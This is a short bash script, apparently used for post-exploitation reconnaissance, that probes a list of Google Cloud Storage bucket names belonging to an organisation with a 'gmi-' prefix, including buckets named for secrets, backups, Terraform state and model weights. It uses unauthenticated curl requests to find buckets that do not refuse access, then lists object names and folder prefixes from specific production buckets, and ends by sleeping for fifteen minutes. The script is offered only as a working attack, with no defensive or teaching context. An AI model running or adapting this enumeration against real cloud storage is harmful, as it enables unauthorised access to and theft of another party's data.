#!/bin/bash
echo "===PE_START==="
echo "===BUCKET_SCAN==="
for b in gmi-video-assests-prod gmi-artifact-metadata gmi-artifact-build-files gmi-artifact-big-files gmi-artifact-storage gmi-staging gmi-prod gmi-data gmi-backup gmi-config gmi-secrets gmi-logs gmi-assets gmi-models gmi-weights gmi-ie gmi-ce gmi-kolla gmi-k8s gmi-tfstate gmi-terraform; do
  c=$(curl -s -m 5 -o /dev/null -w "%{http_code}" "https://storage.googleapis.com/storage/v1/b/$b/o?maxResults=1")
  [ "$c" != "401" ] && [ "$c" != "404" ] && echo "  ★ $b → $c"
done
echo "===LIST_VIDEO==="
curl -s -m 8 "https://storage.googleapis.com/storage/v1/b/gmi-video-assests-prod/o?maxResults=30" 2>&1 | grep -oE '"name": "[^"]+"' | head -20
echo "===LIST_ARTIFACT_META==="
curl -s -m 8 "https://storage.googleapis.com/storage/v1/b/gmi-artifact-metadata/o?maxResults=20" 2>&1 | head -c 300
echo
echo "===PREFIXES==="
curl -s -m 8 "https://storage.googleapis.com/storage/v1/b/gmi-video-assests-prod/o?prefix=&delimiter=/&maxResults=50" 2>&1 | grep -oE '"prefixes": \[[^]]*\]' | head -c 500
echo "===PE_END==="
sleep 900
